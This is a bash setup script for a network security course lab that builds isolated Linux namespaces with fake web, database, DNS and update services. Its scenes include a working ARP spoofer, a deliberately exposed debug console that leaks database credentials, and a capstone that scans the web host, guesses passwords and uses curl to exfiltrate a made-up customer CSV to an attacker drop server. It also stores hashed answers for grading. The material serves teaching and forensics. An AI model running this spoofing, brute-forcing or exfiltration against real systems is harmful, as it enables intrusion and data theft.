#!/usr/bin/env bash
# netsec-lab: the lab network for the escbash course "Network Security".
#
# Runs on: the learner's linux-devops-basic VM, as root. setup.sh installs it
# as /usr/local/sbin/netsec-lab.
#
# It builds a small network of Linux network namespaces INSIDE the VM. The
# VM's own eth0, its routes and its firewall are never touched, and nothing
# in the lab can reach the internet.
#
#   outside 10.66.1.0/24 (bridge lab0)       dmz 10.66.2.0/24    internal 10.66.3.0/24
#   client   10.66.1.20  backup job          web 10.66.2.10      db 10.66.3.20
#   attacker 10.66.1.66  drop server :8080       :80 :443 :2323      :5432
#   ext      10.66.1.53  dns, 10.66.1.80 updates
#   router   10.66.1.1 / 10.66.2.1 / 10.66.3.1 (forwards between the three)
#
# Usage:
#   netsec-lab up                 build the lab (does nothing if it is already up)
#   netsec-lab down               remove the lab
#   netsec-lab reset              down, then up (removes your firewall rules too)
#   netsec-lab status             show the lab and test it; exit 1 if broken
#   netsec-lab scene <name>       start a topic scene: arp-spoof, bastion,
#                                 ratelimit, capstone
#
# Everything in it (names, passwords, customer records) is made up.
set -euo pipefail

LAB=/opt/netsec-lab
ETC=/etc/netsec-lab
STATE=/var/lib/netsec-lab
LOGDIR=/var/log/netsec-lab
NAMESPACES="router client attacker ext web db"
UNIT=escbash-netsec

IP=$(command -v ip)
PY=$(command -v python3)

die() { echo "netsec-lab: $*" >&2; exit 1; }
say() { echo "==> $*"; }
need_root() { [ "$(id -u)" = 0 ] || die "run me as root"; }

# ---------------------------------------------------------------- files

write_files() {
  install -d -m 755 "$LAB" "$LAB/updates/packages" "$LAB/data" "$ETC" "$STATE" "$LOGDIR"
  cat > "$LAB/labsvc.py" <<'PY'
#!/usr/bin/env python3
"""Small services for the escbash Network Security lab. All data is made up."""
import base64, http.server, os, socket, socketserver, ssl, struct, sys, time
import urllib.error, urllib.parse, urllib.request

ETC = "/etc/netsec-lab"
STATE = "/var/lib/netsec-lab"
LOG = "/var/log/netsec-lab"


def now():
    return time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())


def log(name, line):
    with open(os.path.join(LOG, name), "a") as f:
        f.write(f"{now()} {line}\n")


def readkv(path):
    d = {}
    try:
        for ln in open(path):
            ln = ln.strip()
            if ln and not ln.startswith("#") and "=" in ln:
                k, v = ln.split("=", 1)
                d[k.strip()] = v.strip().strip('"').strip("'")
    except OSError:
        pass
    return d


def users():
    d = {}
    try:
        for ln in open(os.path.join(ETC, "web-users")):
            ln = ln.strip()
            if ln and not ln.startswith("#") and ":" in ln:
                u, p = ln.split(":", 1)
                d[u] = p
    except OSError:
        pass
    return d


class HTTP(http.server.ThreadingHTTPServer):
    daemon_threads = True
    request_queue_size = 128
    allow_reuse_address = True

    def handle_error(self, request, client_address):
        pass


class HTTPS(HTTP):
    """TLS handshake in the worker thread, so a silent client cannot block accept()."""

    def __init__(self, addr, handler, ctx):
        super().__init__(addr, handler)
        self.ctx = ctx

    def finish_request(self, request, client_address):
        request.settimeout(10)
        try:
            tls = self.ctx.wrap_socket(request, server_side=True)
        except (OSError, ssl.SSLError):
            return
        self.RequestHandlerClass(tls, client_address, self)


class TCP(socketserver.ThreadingTCPServer):
    daemon_threads = True
    request_queue_size = 128
    allow_reuse_address = True

    def handle_error(self, request, client_address):
        pass


PAGE = """<html><head><title>Ops portal</title></head><body>
<h1>Ops portal</h1>
<form method="post" action="/login">
<input name="username"> <input name="password" type="password"> <button>Log in</button>
</form>
</body></html>
"""


class Base(http.server.BaseHTTPRequestHandler):
    timeout = 10
    sys_version = ""

    def log_message(self, fmt, *args):
        pass

    def send(self, code, body, ctype="text/plain", extra=None):
        b = body.encode()
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(b)))
        for k, v in (extra or {}).items():
            self.send_header(k, v)
        self.end_headers()
        self.wfile.write(b)

    def body(self, limit):
        n = int(self.headers.get("Content-Length") or 0)
        return self.rfile.read(min(n, limit))


class Web(Base):
    server_version = "ops-portal/1.4"

    def note(self, code, who="-"):
        log("web-access.log", f"{self.client_address[0]} {self.command} {self.path} {code} "
            f"user={who} port={self.server.server_address[1]}")

    def do_GET(self):
        if self.path == "/":
            self.send(200, PAGE, "text/html")
            self.note(200)
        elif self.path.startswith("/admin/"):
            who = None
            h = self.headers.get("Authorization", "")
            if h.startswith("Basic "):
                try:
                    u, p = base64.b64decode(h[6:]).decode().split(":", 1)
                    if users().get(u) == p:
                        who = u
                except Exception:
                    pass
            if who:
                self.send(200, "status: ok\nlast_backup: 2026-12-24T23:00:00Z\n")
                self.note(200, who)
            else:
                self.send(401, "login required\n", extra={"WWW-Authenticate": 'Basic realm="ops"'})
                self.note(401)
        else:
            self.send(404, "not found\n")
            self.note(404)

    def do_POST(self):
        data = self.body(65536).decode(errors="replace")
        if self.path == "/login":
            f = urllib.parse.parse_qs(data)
            u = f.get("username", [""])[0]
            p = f.get("password", [""])[0]
            if u and users().get(u) == p:
                self.send(200, f"Welcome, {u}\n", extra={"Set-Cookie": "session=" + os.urandom(8).hex()})
                self.note(200, u)
            else:
                self.send(401, "Login failed\n")
                self.note(401, u or "-")
        else:
            self.send(404, "not found\n")
            self.note(404)


class Debug(socketserver.StreamRequestHandler):
    timeout = 30

    def handle(self):
        log("web-access.log", f"{self.client_address[0]} CONNECT debug-console - user=- port=2323")
        self.wfile.write(b"ops-portal debug console v0.3 (left on since 2019). Type help.\r\n> ")
        for raw in self.rfile:
            cmd = raw.strip().decode(errors="replace")
            if cmd in ("quit", "exit"):
                break
            if cmd == "help":
                out = "commands: help, status, config, quit"
            elif cmd == "status":
                out = "app=ops-portal version=1.4 uptime=41d"
            elif cmd == "config":
                out = "db_host=10.66.3.20 db_port=5432 db_user=portal db_password=Portal-Db-2019"
            else:
                out = "unknown command"
            self.wfile.write(out.encode() + b"\r\n> ")


class Postgres(socketserver.BaseRequestHandler):
    def handle(self):
        log("db.log", f"{self.client_address[0]} connect port=5432")
        self.request.settimeout(5)
        try:
            if self.request.recv(1024):
                msg = b"SFATAL\0C28000\0Mno pg_hba.conf entry for this host\0\0"
                self.request.sendall(b"E" + struct.pack("!I", len(msg) + 4) + msg)
        except OSError:
            pass


class Drop(Base):
    server_version = "drop/0.1"

    def do_GET(self):
        self.send(200, "drop server\n")

    def do_POST(self):
        data = self.body(10 * 1024 * 1024)
        log("drop.log", f"{self.client_address[0]} {self.command} {self.path} bytes={len(data)}")
        self.send(200, f"stored {len(data)} bytes\n")

    do_PUT = do_POST


class Updates(Base):
    server_version = "updates/2.0"

    def do_GET(self):
        root = "/opt/netsec-lab/updates"
        path = os.path.normpath(urllib.parse.urlparse(self.path).path).lstrip("/")
        full = os.path.join(root, path or "index.txt")
        if os.path.isfile(full) and os.path.realpath(full).startswith(root):
            self.send(200, open(full).read())
        else:
            self.send(404, "not found\n")


def web():
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    ctx.load_cert_chain(os.path.join(ETC, "web.crt"), os.path.join(ETC, "web.key"))
    servers = [HTTP(("0.0.0.0", 80), Web), HTTPS(("0.0.0.0", 443), Web, ctx), TCP(("0.0.0.0", 2323), Debug)]
    run(servers)


def run(servers):
    import threading
    for s in servers[1:]:
        threading.Thread(target=s.serve_forever, daemon=True).start()
    servers[0].serve_forever()


def client():
    """The backup job: asks the web server for its status every few seconds."""
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    while True:
        env = readkv(os.path.join(ETC, "client.env"))
        sec = readkv(os.path.join(ETC, "client.secret"))
        url = env.get("URL", "http://10.66.2.10/admin/status")
        ca = env.get("CACERT", os.path.join(ETC, "ca.crt"))
        tok = base64.b64encode(f"{sec.get('USER', '')}:{sec.get('PASS', '')}".encode()).decode()
        req = urllib.request.Request(url, headers={"Authorization": "Basic " + tok,
                                                   "User-Agent": "backup-job/2.1"})
        try:
            if url.startswith("https://"):
                h = urllib.request.HTTPSHandler(context=ssl.create_default_context(cafile=ca))
                op = urllib.request.build_opener(urllib.request.ProxyHandler({}), h)
            else:
                op = opener
            with op.open(req, timeout=3) as r:
                code = str(r.status)
        except urllib.error.HTTPError as e:
            code = str(e.code)
        except Exception:
            code = "ERR"
        tmp = os.path.join(STATE, "client.status.tmp")
        with open(tmp, "w") as f:
            f.write(f"{int(time.time())} {code} {url}\n")
        os.replace(tmp, os.path.join(STATE, "client.status"))
        try:
            time.sleep(float(env.get("INTERVAL", "2")))
        except ValueError:
            time.sleep(2)


def arpspoof(iface, spoof_ip, victim_ip, victim_mac):
    """Tell the victim, once a second, that spoof_ip lives at OUR mac address."""
    s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW)
    s.bind((iface, 0))
    mine = bytes.fromhex(open(f"/sys/class/net/{iface}/address").read().strip().replace(":", ""))
    vmac = bytes.fromhex(victim_mac.replace(":", ""))
    sip, vip = socket.inet_aton(spoof_ip), socket.inet_aton(victim_ip)

    def frame(op, tha):
        arp = struct.pack("!HHBBH", 1, 0x0800, 6, 4, op) + mine + sip + tha + vip
        return vmac + mine + b"\x08\x06" + arp + b"\0" * 18

    while True:
        s.send(frame(2, vmac))      # reply: spoof_ip is-at <our mac>
        s.send(frame(1, b"\0" * 6))  # request: who-has victim? tell spoof_ip (at our mac)
        time.sleep(1)


if __name__ == "__main__":
    mode = sys.argv[1]
    if mode == "web":
        web()
    elif mode == "db":
        run([TCP(("0.0.0.0", 5432), Postgres)])
    elif mode == "drop":
        run([HTTP(("0.0.0.0", 8080), Drop)])
    elif mode == "updates":
        run([HTTP(("10.66.1.80", 80), Updates)])
    elif mode == "client":
        client()
    elif mode == "arpspoof":
        arpspoof(*sys.argv[2:6])
    else:
        sys.exit(f"unknown mode {mode}")
PY
  chmod 755 "$LAB/labsvc.py"

  cat > "$LAB/updates/index.txt" <<'EOF'
updates mirror for the ops portal (lab)
packages/index.txt lists the current packages
EOF
  cat > "$LAB/updates/packages/index.txt" <<'EOF'
ops-portal 1.5.0 sha256=4f6c1d3e0a9b7c2d5e8f1a2b3c4d5e6f708192a3b4c5d6e7f8091a2b3c4d5e6f
backup-job 2.2.0 sha256=9a8b7c6d5e4f30211203f4e5d6c7b8a99a8b7c6d5e4f30211203f4e5d6c7b8a9
EOF

  # Credentials: made up, random per machine, created once.
  if [ ! -s "$ETC/client.secret" ]; then
    pw="bk-$(openssl rand -hex 5)"
    printf 'USER=backup-bot\nPASS=%s\n' "$pw" > "$ETC/client.secret"
    printf '%s' "$pw" | sha256sum | cut -d' ' -f1 > "$STATE/backup-bot.initial.sha256"
    {
      echo "# user:password for the ops portal on web (lab only)"
      echo "backup-bot:$pw"
      echo "admin:$(openssl rand -hex 12)"
      echo "ops-admin:$(openssl rand -hex 12)"
      echo "deploy:$(openssl rand -hex 12)"
      echo "j.martin:$(openssl rand -hex 12)"
    } > "$ETC/web-users"
  fi
  chmod 600 "$ETC/client.secret" "$ETC/web-users"
  if [ ! -s "$ETC/client.env" ]; then
    cat > "$ETC/client.env" <<'EOF'
# The backup job on client (10.66.1.20) reads this file before every request.
URL=http://10.66.2.10/admin/status
CACERT=/etc/netsec-lab/ca.crt
INTERVAL=2
EOF
  fi

  # A small lab CA and a certificate for web (10.66.2.10, web.lab.test).
  if [ ! -s "$ETC/web.crt" ] || [ ! -s "$ETC/ca.crt" ]; then
    local t; t=$(mktemp -d)
    openssl req -x509 -newkey ec -pkeyopt ec_paramgen_curve:P-256 -nodes -days 825 \
      -subj "/CN=netsec lab CA" -keyout "$ETC/ca.key" -out "$ETC/ca.crt" >/dev/null 2>&1
    openssl req -new -newkey ec -pkeyopt ec_paramgen_curve:P-256 -nodes \
      -subj "/CN=web.lab.test" -keyout "$ETC/web.key" -out "$t/web.csr" >/dev/null 2>&1
    printf 'subjectAltName=IP:10.66.2.10,DNS:web.lab.test\nextendedKeyUsage=serverAuth\n' > "$t/ext"
    openssl x509 -req -in "$t/web.csr" -CA "$ETC/ca.crt" -CAkey "$ETC/ca.key" -CAcreateserial \
      -days 825 -extfile "$t/ext" -out "$ETC/web.crt" >/dev/null 2>&1
    rm -rf "$t"
    chmod 600 "$ETC/ca.key" "$ETC/web.key"
  fi
  touch "$LOGDIR/web-access.log" "$LOGDIR/db.log" "$LOGDIR/drop.log"
}

# ---------------------------------------------------------------- network

noipv6() { local f="/proc/sys/net/ipv6/conf/$1/disable_ipv6"; [ -w "$f" ] && echo 1 > "$f" || true; }

# attach <ns> <ifname-in-ns> <ip/len> <mac>: a veth from the ns to bridge lab0
attach() {
  local ns=$1 ifn=$2 addr=$3 mac=$4 host="v-$1"
  "$IP" link add "$host" type veth peer name "t-$ns"
  noipv6 "$host"
  "$IP" link set "t-$ns" netns "$ns"
  "$IP" -n "$ns" link set "t-$ns" name "$ifn" address "$mac"
  "$IP" link set "$host" master lab0 up
  "$IP" -n "$ns" addr add "$addr" dev "$ifn"
  "$IP" -n "$ns" link set "$ifn" up
}

# p2p <tag> <ns-a> <if-a> <ip-a> <mac-a> <ns-b> <if-b> <ip-b> <mac-b>: a veth cable
p2p() {
  local tag=$1; shift
  "$IP" link add "t-$tag-a" type veth peer name "t-$tag-b"
  "$IP" link set "t-$tag-a" netns "$1"
  "$IP" link set "t-$tag-b" netns "$5"
  "$IP" -n "$1" link set "t-$tag-a" name "$2" address "$4"
  "$IP" -n "$5" link set "t-$tag-b" name "$6" address "$8"
  "$IP" -n "$1" addr add "$3" dev "$2"
  "$IP" -n "$5" addr add "$7" dev "$6"
  "$IP" -n "$1" link set "$2" up
  "$IP" -n "$5" link set "$6" up
}

start_unit() { # start_unit <name> <ns> <command...>
  local name="$UNIT-$1" ns=$2; shift 2
  systemctl is-active --quiet "$name" && return 0
  systemctl reset-failed "$name" >/dev/null 2>&1 || true
  systemd-run --quiet --collect --unit="$name" "$IP" netns exec "$ns" "$@"
}

build() {
  say "Building the lab network (namespaces: $NAMESPACES)"
  # The VM itself: bridged lab frames must not go through the VM's own
  # iptables, and namespace firewalls may write log lines.
  [ -w /proc/sys/net/bridge/bridge-nf-call-iptables ] && echo 0 > /proc/sys/net/bridge/bridge-nf-call-iptables || true
  [ -w /proc/sys/net/bridge/bridge-nf-call-arptables ] && echo 0 > /proc/sys/net/bridge/bridge-nf-call-arptables || true
  [ -w /proc/sys/net/netfilter/nf_log_all_netns ] && echo 1 > /proc/sys/net/netfilter/nf_log_all_netns || true

  for ns in $NAMESPACES; do
    "$IP" link del "v-$ns" >/dev/null 2>&1 || true
    "$IP" netns add "$ns"
    "$IP" netns exec "$ns" sh -c 'echo 1 > /proc/sys/net/ipv6/conf/all/disable_ipv6; echo 1 > /proc/sys/net/ipv6/conf/default/disable_ipv6' 2>/dev/null || true
    "$IP" -n "$ns" link set lo up
    mkdir -p "/etc/netns/$ns"
    echo "nameserver 10.66.1.53" > "/etc/netns/$ns/resolv.conf"
  done

  "$IP" link add lab0 type bridge
  noipv6 lab0
  "$IP" link set lab0 up

  attach router   out0 10.66.1.1/24  02:66:01:00:00:01
  attach client   eth0 10.66.1.20/24 02:66:01:00:00:20
  attach attacker eth0 10.66.1.66/24 02:66:01:00:00:66
  attach ext      eth0 10.66.1.53/24 02:66:01:00:00:53
  "$IP" -n ext addr add 10.66.1.80/24 dev eth0
  p2p dmz router dmz0 10.66.2.1/24 02:66:02:00:00:01  web eth0 10.66.2.10/24 02:66:02:00:00:10
  p2p int router int0 10.66.3.1/24 02:66:03:00:00:01  db  eth0 10.66.3.20/24 02:66:03:00:00:20

  for ns in client attacker ext; do "$IP" -n "$ns" route add default via 10.66.1.1; done
  "$IP" -n web route add default via 10.66.2.1
  "$IP" -n db route add default via 10.66.3.1
  "$IP" netns exec router sh -c 'echo 1 > /proc/sys/net/ipv4/ip_forward'

  say "Starting the lab services"
  start_unit web      web      "$PY" -u "$LAB/labsvc.py" web
  start_unit db       db       "$PY" -u "$LAB/labsvc.py" db
  start_unit drop     attacker "$PY" -u "$LAB/labsvc.py" drop
  start_unit updates  ext      "$PY" -u "$LAB/labsvc.py" updates
  start_unit dns      ext      "$(command -v dnsmasq)" --keep-in-foreground --conf-file=/dev/null \
    --no-resolv --no-hosts --bind-interfaces --listen-address=10.66.1.53 --user=root --group=root \
    --pid-file=/run/netsec-lab-dnsmasq.pid --log-queries --log-facility=- --local=/test/ \
    --host-record=web.lab.test,10.66.2.10 --host-record=db.lab.test,10.66.3.20 \
    --host-record=updates.example.test,10.66.1.80 --host-record=drop.example.test,10.66.1.66 \
    --host-record=ns.lab.test,10.66.1.53
  start_unit client   client   "$PY" -u "$LAB/labsvc.py" client
}

listening() { # listening <ns> <t|u> <port>
  "$IP" netns exec "$1" ss -Hln"$2" "sport = :$3" 2>/dev/null | grep -q .
}

wait_ready() {
  local i
  for i in $(seq 1 40); do
    if listening web t 80 && listening web t 443 && listening web t 2323 && listening db t 5432 \
       && listening attacker t 8080 && listening ext t 80 && listening ext u 53; then
      return 0
    fi
    sleep 0.25
  done
  return 1
}

down_all() {
  systemctl stop "$UNIT-*" >/dev/null 2>&1 || true
  systemctl reset-failed "$UNIT-*" >/dev/null 2>&1 || true
  local ns
  for ns in $NAMESPACES; do
    if [ -e "/run/netns/$ns" ]; then
      "$IP" netns pids "$ns" 2>/dev/null | xargs -r kill 2>/dev/null || true
      "$IP" netns del "$ns" 2>/dev/null || true
    fi
    rm -rf "/etc/netns/$ns"
  done
  "$IP" link del lab0 >/dev/null 2>&1 || true
  local i
  for i in $(seq 1 20); do
    "$IP" -o link show 2>/dev/null | grep -qE ': (v-[a-z]+|t-[a-z0-9-]+)[@:]' || break
    sleep 0.25
  done
}

# ---------------------------------------------------------------- status

is_up() {
  local ns
  for ns in $NAMESPACES; do [ -e "/run/netns/$ns" ] || return 1; done
  "$IP" link show lab0 >/dev/null 2>&1 || return 1
  for u in web db drop updates dns client; do systemctl is-active --quiet "$UNIT-$u" || return 1; done
  return 0
}

status() {
  local ok=0
  if ! is_up; then
    echo "netsec-lab: the lab is DOWN (run: netsec-lab up)"
    return 1
  fi
  printf '%-9s %-28s %s\n' NAMESPACE ADDRESSES SERVICES
  local ns addrs
  for ns in $NAMESPACES; do
    addrs=$("$IP" -n "$ns" -4 -o addr show | awk '$2 != "lo" {sub("/.*","",$4); printf "%s ", $4}')
    case $ns in
      router)   s="forwards between the three networks" ;;
      client)   s="backup job: $(cut -d' ' -f2- "$STATE/client.status" 2>/dev/null || echo 'no result yet')" ;;
      attacker) s="drop server tcp/8080" ;;
      ext)      s="dns udp/53 on .53, updates http tcp/80 on .80" ;;
      web)      s="http tcp/80, https tcp/443, debug console tcp/2323" ;;
      db)       s="postgres tcp/5432" ;;
    esac
    printf '%-9s %-28s %s\n' "$ns" "$addrs" "$s"
  done
  echo
  chk() { if "$@" >/dev/null 2>&1; then echo "ok    $label"; else echo "FAIL  $label"; ok=1; fi; }
  label="client can ping web (10.66.2.10)"; chk "$IP" netns exec client ping -c 1 -W 2 10.66.2.10
  label="web can ping db (10.66.3.20)"; chk "$IP" netns exec web ping -c 1 -W 2 10.66.3.20
  label="services are listening"; chk wait_ready
  for u in arpspoof sshd-router sshd-db; do
    systemctl is-active --quiet "$UNIT-$u" && echo "scene $u is running"
  done
  return $ok
}

# ---------------------------------------------------------------- scenes

mac_of() { "$IP" -n "$1" link show "$2" | awk '/link\/ether/ {print $2}'; }

scene_arp_spoof() {
  "$IP" netns exec attacker sh -c '
    echo 1 > /proc/sys/net/ipv4/ip_forward
    echo 0 > /proc/sys/net/ipv4/conf/all/send_redirects
    echo 0 > /proc/sys/net/ipv4/conf/eth0/send_redirects'
  start_unit arpspoof attacker "$PY" -u "$LAB/labsvc.py" arpspoof eth0 10.66.1.1 10.66.1.20 "$(mac_of client eth0)"
  local i
  for i in $(seq 1 20); do
    "$IP" -n client neigh show 10.66.1.1 | grep -q "$(mac_of attacker eth0)" && { say "Scene arp-spoof is running"; return 0; }
    "$IP" netns exec client ping -c 1 -W 1 10.66.1.1 >/dev/null 2>&1 || true
    sleep 0.5
  done
  die "scene arp-spoof did not start"
}

sshd_conf() { # sshd_conf <ns> <listen-ip> <extra lines>
  cat > "$ETC/ssh/sshd_$1.conf" <<EOF
# sshd for the lab host $1 only. The VM's own sshd (port 22) is not touched.
Port 2222
ListenAddress $2
HostKey $ETC/ssh/ssh_host_ed25519_key
PidFile /run/netsec-lab-sshd-$1.pid
AuthorizedKeysFile $ETC/ssh/%u.keys
AllowUsers netops
PermitRootLogin no
PasswordAuthentication no
KbdInteractiveAuthentication no
UsePAM yes
X11Forwarding no
AllowAgentForwarding no
PermitTunnel no
GatewayPorts no
PrintMotd no
LogLevel VERBOSE
$3
EOF
}

scene_bastion() {
  id netops >/dev/null 2>&1 || useradd -m -s /bin/bash -c "lab operator" netops
  install -d -m 755 "$ETC/ssh" /run/sshd
  [ -s "$ETC/ssh/ssh_host_ed25519_key" ] || ssh-keygen -q -t ed25519 -N '' -C netsec-lab -f "$ETC/ssh/ssh_host_ed25519_key"
  touch "$ETC/ssh/netops.keys"
  chmod 644 "$ETC/ssh/netops.keys"
  sshd_conf router 10.66.1.1 "$(printf 'AllowTcpForwarding yes\nPermitOpen 10.66.3.20:2222')"
  sshd_conf db 10.66.3.20 "AllowTcpForwarding no"
  /usr/sbin/sshd -t -f "$ETC/ssh/sshd_router.conf"
  /usr/sbin/sshd -t -f "$ETC/ssh/sshd_db.conf"
  start_unit sshd-router router /usr/sbin/sshd -D -e -f "$ETC/ssh/sshd_router.conf"
  start_unit sshd-db db /usr/sbin/sshd -D -e -f "$ETC/ssh/sshd_db.conf"
  # The internal network is reachable from outside only through the bastion.
  "$IP" netns exec router nft -f - <<'EOF'
table inet bastion_scene
delete table inet bastion_scene
table inet bastion_scene {
  chain forward {
    type filter hook forward priority 0; policy accept;
    iifname "out0" oifname "int0" counter drop
  }
}
EOF
  local i
  for i in $(seq 1 20); do
    listening router t 2222 && listening db t 2222 && { say "Scene bastion is running"; return 0; }
    sleep 0.25
  done
  die "scene bastion did not start"
}

scene_ratelimit() {
  install -d -m 755 /var/www/netsec-login
  cat > /var/www/netsec-login/index.html <<'EOF'
<html><head><title>Login</title></head>
<body><h1>Ops portal login</h1>
<form method="post" action="/login"><input name="username"> <input name="password" type="password"> <button>Log in</button></form>
</body></html>
EOF
  say "Scene ratelimit is ready: /var/www/netsec-login/index.html"
}

sha() { printf '%s' "$1" | sha256sum | cut -d' ' -f1; }

scene_capstone() {
  local ev=/root/netsec/evidence pcap=/root/netsec/evidence/attack.pcap
  install -d -m 700 /root/netsec "$ev"
  rm -f "$pcap"

  local accounts=(ops-admin deploy j.martin)
  local words=(winter2026 Password1 letmein qwerty123 admin123 changeme welcome1 dragon42
               sunshine7 football9 monkey11 shadow99 master2026 summer2026 trustno1 Autumn-Leaf-26)
  local x="10.66.1.$((100 + RANDOM % 100))"
  local acct=${accounts[RANDOM % 3]}
  local k=$((7 + RANDOM % 9))
  local pw=${words[k]}
  local file
  file="customers-export-$(printf '%04d' $((RANDOM % 10000))).csv"

  # The guessed account gets the weak password the attacker finds.
  sed -i "/^$acct:/d" "$ETC/web-users"
  echo "$acct:$pw" >> "$ETC/web-users"

  # Our own made-up customer export.
  {
    echo "id,name,email,city,plan"
    local first=(Asha Ben Carla Dev Emma Farid Grace Hiro Ines Jonas) last=(Rao Silva Novak Kim Weber)
    local i
    for i in $(seq 1 40); do
      echo "$((1000 + i)),${first[i % 10]} ${last[i % 5]},customer$i@example.com,Springfield,$( [ $((i % 3)) = 0 ] && echo pro || echo basic)"
    done
  } > "$LAB/data/$file"
  local bytes; bytes=$(stat -c %s "$LAB/data/$file")

  # The attacker uses a second address for this attack.
  local a
  for a in $("$IP" -n attacker -4 -o addr show dev eth0 | awk '{print $4}'); do
    [ "$a" = 10.66.1.66/24 ] || "$IP" -n attacker addr del "$a" dev eth0
  done
  "$IP" -n attacker addr add "$x/24" dev eth0
  "$IP" -n attacker route replace 10.66.2.0/24 via 10.66.1.1 src "$x"
  sleep 0.5

  say "Recording the attack on the router's dmz0 interface (about 12 seconds)"
  "$IP" netns exec router tcpdump -i dmz0 -n -s 0 -U -w "$pcap" >/dev/null 2>&1 &
  local tp=$!
  sleep 2
  "$IP" netns exec attacker nmap -n -Pn -sS -T4 -S "$x" -e eth0 -p 1-1024,2323,3306,5432,8080 10.66.2.10 >/dev/null 2>&1 || true
  sleep 1
  local w code
  for w in "${words[@]}"; do
    code=$("$IP" netns exec attacker curl -s -o /dev/null -w '%{http_code}' --max-time 3 --interface "$x" \
      -A "Mozilla/5.0 (X11; Linux x86_64)" -d "username=$acct&password=$w" http://10.66.2.10/login || true)
    sleep 0.2
    [ "$code" = 200 ] && break
  done
  sleep 1
  "$IP" netns exec web curl -s -o /dev/null --max-time 5 -X POST -H "Content-Type: text/csv" \
    -H "X-File-Name: $file" --data-binary "@$LAB/data/$file" "http://$x:8080/upload/$file" || true
  sleep 3
  kill -INT "$tp" 2>/dev/null || true
  wait "$tp" 2>/dev/null || true

  local ports
  ports=$(tcpdump -nr "$pcap" "src host 10.66.2.10 and dst host $x and tcp[tcpflags] & (tcp-syn|tcp-ack) == (tcp-syn|tcp-ack)" 2>/dev/null \
    | awk '{print $3}' | sed 's/.*\.//' | sort -un | paste -sd, -)
  [ "$ports" = "80,443,2323" ] || die "capstone capture looks wrong (open ports: '$ports'); run the setup again"
  tcpdump -nr "$pcap" -A > "$STATE/capstone.txt" 2>/dev/null || true
  grep -q "X-File-Name: $file" "$STATE/capstone.txt" || die "capstone capture has no upload; run the setup again"
  rm -f "$STATE/capstone.txt"

  {
    echo "attacker_ip=$(sha "$x")"
    echo "open_ports=$(sha "$ports")"
    echo "account=$(sha "$acct")"
    echo "password=$(sha "$pw")"
    echo "exfil_file=$(sha "$file")"
    echo "exfil_bytes=$(sha "$bytes")"
  } > "$STATE/capstone.sha256"
  chmod 600 "$STATE/capstone.sha256"
  cat > "$ev/README.txt" <<EOF
Evidence for the ops portal investigation (lab, made-up data)

attack.pcap  captured with tcpdump on the router's dmz0 interface, the link
             to web (10.66.2.10). Everything that reached web or left it
             during the capture is in this file.
Known good:  client 10.66.1.20 runs the backup job. It is a normal user and
             must keep working.
EOF
  say "Scene capstone is ready: $pcap ($(tcpdump -nr "$pcap" 2>/dev/null | wc -l) packets)"
}

# ---------------------------------------------------------------- main

cmd=${1:-status}
case $cmd in
  up)
    need_root
    write_files
    if is_up; then echo "netsec-lab: the lab is already up"; else down_all; build; fi
    wait_ready || die "lab services did not start; run: netsec-lab reset"
    status
    ;;
  down)
    need_root; down_all; echo "netsec-lab: the lab is down" ;;
  reset)
    need_root; write_files; down_all; build
    wait_ready || die "lab services did not start"
    status ;;
  status)
    status ;;
  scene)
    need_root
    is_up || die "the lab is down (run: netsec-lab up)"
    case ${2:-} in
      arp-spoof) scene_arp_spoof ;;
      bastion)   scene_bastion ;;
      ratelimit) scene_ratelimit ;;
      capstone)  scene_capstone ;;
      *) die "unknown scene '${2:-}' (arp-spoof, bastion, ratelimit, capstone)" ;;
    esac ;;
  *)
    sed -n '2,26p' "$0"; exit 2 ;;
esac
